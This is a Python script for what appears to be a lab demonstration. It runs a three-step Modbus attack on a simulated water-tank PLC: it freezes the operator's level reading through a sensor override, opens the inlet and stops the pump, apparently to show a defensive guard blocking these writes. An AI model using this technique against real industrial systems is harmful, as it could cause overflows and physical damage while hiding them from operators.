"""The simulated HydroShield attack: three Modbus writes from the attacker's address.

1. Freeze the operator's view: OVERRIDE_ENABLE = 1, OVERRIDE_VALUE = current level.
2. Open the inlet valve: INLET_CMD = 1.
3. Stop the outlet pump: PUMP_CMD = 0.

Each write travels the real path: attacker -> control network -> Guard -> PLC.
The script only ever targets the lab: anything outside the lab networks is refused.
"""

import asyncio
import ipaddress
import os
import sys
import time
from collections.abc import Callable
from dataclasses import dataclass

from pymodbus.client import AsyncModbusTcpClient

from attack.banner import big
from plant.plc import INLET_CMD, LEVEL_REPORTED, OVERRIDE_ENABLE, PUMP_CMD

LAB_NETWORKS = [ipaddress.ip_network("172.20.0.0/24"), ipaddress.ip_network("127.0.0.0/8")]
STEP_INTERVAL_S = 1.5
FALLBACK_LEVEL = 550

EXCEPTION_NAMES = {1: "illegal function", 2: "illegal data address", 3: "illegal data value",
                   4: "device failure", 11: "gateway target failed to respond"}


class TargetRefused(Exception):
    """The target is not on a HydroShield lab network."""


@dataclass(frozen=True)
class StepResult:
    step: int
    title: str
    accepted: bool
    detail: str
    time: float


def check_lab_target(host: str) -> None:
    """Refuse anything that is not a literal address on a lab network."""
    try:
        address = ipaddress.ip_address(host)
    except ValueError as error:
        raise TargetRefused(f"{host!r} is not an IP address; the attack only targets lab addresses") from error
    if not any(address in network for network in LAB_NETWORKS):
        raise TargetRefused(f"{host} is outside the HydroShield lab networks; refusing to attack it")


def safe_output(stream) -> str:
    """Configure replacement of unencodable characters and return a supported banner glyph."""
    if hasattr(stream, "reconfigure"):
        stream.reconfigure(errors="replace")
    try:
        "\u2588".encode(stream.encoding or "ascii")
        return "\u2588"
    except (UnicodeEncodeError, LookupError):
        return "#"


class Console:
    """Terminal output for attack events."""

    def __init__(self) -> None:
        self.block = safe_output(sys.stdout)
        colour = sys.stdout.isatty() or os.getenv("FORCE_COLOR")
        self.red, self.green, self.bold, self.reset = (
            ("\033[91m", "\033[92m", "\033[1m", "\033[0m") if colour and not os.getenv("NO_COLOR") else ("",) * 4)

    def say(self, text: str = "") -> None:
        print(text, flush=True)

    def headline(self, text: str, colour: str = "") -> None:
        self.say(f"{colour}{self.bold}{big(text, self.block)}{self.reset}\n")

    def result(self, result: StepResult) -> None:
        if result.accepted:
            self.headline("ACCEPTED", self.green)
        else:
            self.headline("BLOCKED", self.red)
        self.say(f"  {result.detail}\n")


async def run_attack(host: str, port: int, source: str | None = None,
                     console: Console | None = None,
                     on_step: Callable[[StepResult], None] = lambda _: None) -> list[StepResult]:
    """Run the three attack steps against host:port and return what happened to each."""
    check_lab_target(host)
    console = console or Console()
    client = AsyncModbusTcpClient(host, port=port, source_address=(source, 0) if source else None,
                                  timeout=2, retries=0)
    console.say(f"Target {host}:{port} (Modbus TCP), from {source or 'this host'}\n")
    if not await client.connect():
        raise ConnectionError(f"cannot connect to {host}:{port}")
    results = []
    try:
        level = FALLBACK_LEVEL
        reading = await client.read_holding_registers(LEVEL_REPORTED, count=1)
        if not reading.isError():
            level = reading.registers[0]
        console.say(f"Reconnaissance: the operator currently sees {level / 10:.1f}%\n")

        steps = [
            (1, "Freeze the operator's view", OVERRIDE_ENABLE, [1, level],
             f"sensor override ON, reading frozen at {level / 10:.1f}%"),
            (2, "Open the inlet valve", INLET_CMD, [1], "INLET_CMD = 1"),
            (3, "Stop the outlet pump", PUMP_CMD, [0], "PUMP_CMD = 0"),
        ]
        for number, title, register, values, what in steps:
            if number > 1:
                await asyncio.sleep(STEP_INTERVAL_S)
            console.headline(f"STEP {number}")
            console.say(f"  {title}: {what}")
            sent = time.time()
            if len(values) == 1:
                response = await client.write_register(register, values[0])
            else:
                response = await client.write_registers(register, values)
            if response.isError():
                code = response.exception_code
                detail = f"Rejected with Modbus exception {code:02d} ({EXCEPTION_NAMES.get(code, 'unknown')})"
                result = StepResult(number, title, False, detail, sent)
            else:
                result = StepResult(number, title, True, "Write acknowledged by the target", sent)
            console.result(result)
            results.append(result)
            on_step(result)
    finally:
        client.close()
    accepted = sum(r.accepted for r in results)
    console.headline("DONE")
    console.say(f"{accepted} of {len(results)} commands accepted.")
    return results
